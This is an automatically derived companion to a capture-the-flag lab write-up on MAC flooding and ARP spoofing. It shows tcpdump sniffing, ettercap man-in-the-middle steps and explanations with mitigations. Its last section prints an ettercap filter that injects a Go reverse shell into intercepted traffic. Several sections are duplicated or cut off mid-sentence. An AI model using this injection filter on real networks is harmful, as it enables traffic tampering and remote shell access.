# L2 MAC Flooding & ARP Spoofing

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5CB580FD649FCC65`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: L2 MAC Flooding & ARP Spoofing.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/L2%20MAC%20Flooding%20&%20ARP%20Spoofing.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

Start Machine While it's not required, ideally, you should have a general understanding of OSI Model Layer 2 (L2) network switches work, what a MAC table is, what the Address Resolution Protocol (ARP) does, and how to use Wireshark at a basic level. If you're not comfortable with these topics, please check out the Network and Linux Fundamentals modules and Wireshark room. Now that we've covered the prerequisites go ahead and start the machine and let's get started! _Please, allow a minimum of 5 minutes for the machine(s) to get the services fully up and running, before connecting via SSH._ Answer the questions below I understand and have started the machine by pressing the Start Machine butt

## Concept

Start Machine While it's not required, ideally, you should have a general understanding of OSI Model Layer 2 (L2) network switches work, what a MAC table is, what the Address Resolution Protocol (ARP) does, and how to use Wireshark at a basic level. If you're not comfortable with these topics, please check out the Network and Linux Fundamentals modules and Wireshark room. Now that we've covered the prerequisites go ahead and start the machine and let's get started! _Please, allow a minimum of 5 minutes for the machine(s) to get the services fully up and running, before connecting via SSH._ Answer the questions below I understand and have started the machine by pressing the Start Machine butt

## Objective

Reproduce the documented solution for L2 MAC Flooding & ARP Spoofing and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Network Discovery
- Passive Network Sniffing
- Sniffing while MAC Flooding
- Man-in-the-Middle: Intro to ARP Spoofing

## Tools

nmap, curl, netcat, python, file, wireshark, tcpdump

## Phases

### recon: Network Discovery

As mentioned previously, the host is connected to one or more additional networks. You are currently connected to the machine via SSH on Ethernet adapter eth0. The network of interest is connected with Ethernet adapter eth1. First, have a look at the adapter: ip address show eth1 or the shorthand version: ip a s eth1 Using this knowledge, answer questions #1 and #2. Now, use the network enumeration tool of your choice, e.g., ping, a bash or python script, or Nmap (pre-installed) to discover othe

**Expected:** ┌──(kali㉿kali)-[~]
└─$ ssh admin@{target_ip}
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:QKJ7M2afSUAQcRjyw4fi0Jb4Hik8yPJz4AQI2rAr63A.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
admin@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 20.04.4 LTS (GNU/Linux 5.4.0-100-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

 System information disabled due to load higher than 1.0

 * Super-optimized for small spaces - read how we shrank the memory
   footprint of MicroK8s to make it the smallest full K8s around.

   https://ubuntu.com/blog/microk8s-memory-optimisation

5 updates can be applied immediately.
To see these additional updates run: apt list --upgradable

The li

### analysis: Passive Network Sniffing

Simply scanning those hosts won't help us gather any useful information, and you may be asking, what could a pentester do in this situation? Depending on the rules of engagement and scope, you could try sniffing traffic on this network. The diagram below describes your current situation where you are the Attacker and have persistent access to eve. Let's try running tcpdump on the eth1 network interface: tcpdump -i eth1 Optionally, for a more verbose output that prints each packet (minus its link

Documented artifact:
root@eve:~# tcpdump -A -i eth1 -w /tmp/tcpdump.pcap
tcpdump: listening on eth1, link-type EN10MB (Ethernet), capture size 262144 bytes
^C76 packets captured
76 packets received by filter
0 packets dropped by kernel

This is a command used in the command-line interface of the `tcpdump` tool. The options used in the command are:

-   `-A`: This option sets the output format to ASCII. This means that the captured packets will be displayed in a human-readable format, instead of in their raw binary form.
    
-   `-i eth1`: This option specifies the interface to be used, in this case, Ethernet interface 1. `tcpdump` will capture and display packets transmitted and received through this interface.
    
-   `-w /tmp/tcpdump.pcap`: This option writes the captured packets to a file in the PCAP format. The file will be saved in the `/tmp` directory with the name `tcpdump.pcap`.
    

`tcpdump` is a tool for capturing and displaying network packets. In this command, the `tc

**Expected:** output that prints each packet (minus its link level header) in ASCII format: tcpdump -A -i eth1 Try to answer questions #1 through #2.

### analysis: Sniffing while MAC Flooding

Unfortunately, we weren't able to capture any interesting traffic so far. However, we're not going to give up this easily! So, how can we capture more network traffic? As mentioned in the room description, we could try to launch a MAC flooding attack against the L2-Switch. Beware: MAC flooding could trigger an alarm in a SOC. No, seriously, suspicious layer 2 traffic can easily be detected and reported by state-of-the-art and properly configured network devices. Even worse, your network port cou

Documented artifact:
A MAC Flood attack is a type of denial-of-service (DoS) attack that targets the Media Access Control (MAC) address table of a network switch. The goal of this attack is to exhaust the MAC address table of the switch, causing it to flood broadcast traffic to all devices on the network. This flood of broadcast traffic can cause the switch to become overwhelmed and unavailable, leading to a disruption of network services.

The attacker typically sends a large number of packets to the target switch with fake or randomly generated source MAC addresses. The switch stores these addresses in its MAC address table and uses them to forward traffic to the correct destination. As the number of fake MAC addresses grows, the switch eventually runs out of space in its MAC address table, causing it to flood broadcast traffic to all devices on the network.

Mac Flood attacks can be mitigated by configuring port security on switches, which limits the number of MAC addresses that c

**Fallback:** if we're successful, the switch will resort to fail-open mode and temporarily operate similarly to a network hub – forwarding all received frames to every connected port (aside from the port the traffic originated from).

### analysis: Man-in-the-Middle: Intro to ARP Spoofing

As you may have noticed, MAC Flooding can be considered a real "noisy" technique. In order to reduce the risk of detection and DoS we will leave macof aside for now. Instead, we are going to perform so-called ARP cache poisoning attacks against Alice and Bob, in an attempt to become a fully-fledged Man-in-the-Middle (MITM). For a deeper understanding of this technique, read the Wikipedia article on ARP spoofing. _tl;dr – "an attacker sends (spoofed) ARP messages […] to associate the attacker's M

Documented artifact:
ARP (Address Resolution Protocol) cache poisoning, also known as ARP spoofing, is a type of network attack in which an attacker sends false ARP messages to a network, causing the mapping between IP addresses and MAC addresses to become incorrect. This results in the attacker being able to intercept, modify, or redirect network traffic intended for other devices on the network.

The attack works by tricking the target device into believing that the attacker's MAC address is associated with the IP address of another device on the network, such as a router or server. This causes the target device to send all its network traffic to the attacker instead of its intended destination. The attacker can then use this intercepted traffic to steal sensitive information, inject malware, or perform other malicious actions.

To prevent ARP cache poisoning, network administrators can use techniques such as static ARP entries, ARP inspection, and IP/MAC binding. Additionally, usi

### analysis: Man-in-the-Middle: Sniffing

Start Machine In this somewhat altered scenario, Alice and Bob are running a different OS (Ubuntu) with its default ARP implementation and no protective controls on their machines. As in the previous task, try to establish a MITM using ettercap and see if Ubuntu (by default) is falling prey to it. After starting the VM attached to this task, you can log on via SSH with the same credentials as before: Username: admin Password: <REDACTED_SECRET> _As with the previous machine, please, also allow a minimum of

**Expected:** ┌──(kali㉿kali)-[~]
└─$ ssh admin@{target_ip}  
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:QKJ7M2afSUAQcRjyw4fi0Jb4Hik8yPJz4AQI2rAr63A.
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:268: [hashed name]
    ~/.ssh/known_hosts:270: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
admin@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 20.04.4 LTS (GNU/Linux 5.4.0-107-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

 System information disabled due to load higher than 1.0

 * Super-optimized for small spaces - read how we shrank the memory
   footprint of MicroK8s to make it the smallest full K8s around.

   https://ubuntu.com/blog/microk8s-memory-optimisation

25 updat

### analysis: Man-in-the-Middle: Manipulation

As a pentester, your first approach would be to try to hack Bob's web server. For the purpose of this room, let's assume it's impossible. Also, capturing basic auth credentials won't help for password reuse or similar attacks. So, let's advance our ongoing ARP poisoning attack into a fully-fledged MITM that includes packet manipulation! As Alice's packets pass through your attacker machine (eve), we can tamper with them. How can we go about doing this? Ettercap comes with an -F option that allow

**Expected:** ┌──(kali㉿kali)-[~/learning_l2_mac]
└─$ cat whoami.ecf 
if (ip.proto == TCP && tcp.src == 4444 && search(DATA.data, "whoami") ) {
    log(DATA.data, "/root/ettercap.log");
    replace("whoami", "echo 'package main;import\"os/exec\";import\"net\";func main(){c,_:=net.Dial(\"tcp\",\"{target_ip}:6666\");cmd:=exec.Command(\"/bin/sh\");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go &" );
    msg("###### ETTERFILTER: substituted 'whoami' with reverse shell. ######\n");
}

Este es un script de ettercap filter que modifica un paquete TCP si se cumple la condición especificada. La condición es que si el protocolo es TCP y el puerto origen es 4444 y el contenido del paquete contiene la cadena "whoami", se registrará el contenido del paquete en un archivo llamado "/root/ettercap.log". Luego, se reemplazará la cadena "whoami" con un comando que escribirá un programa en Go en el archivo "/tmp/t.go" y luego ejecutará ese programa en segundo plano. El programa en G

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `L2 MAC Flooding & ARP Spoofing.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/L2%20MAC%20Flooding%20&%20ARP%20Spoofing.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
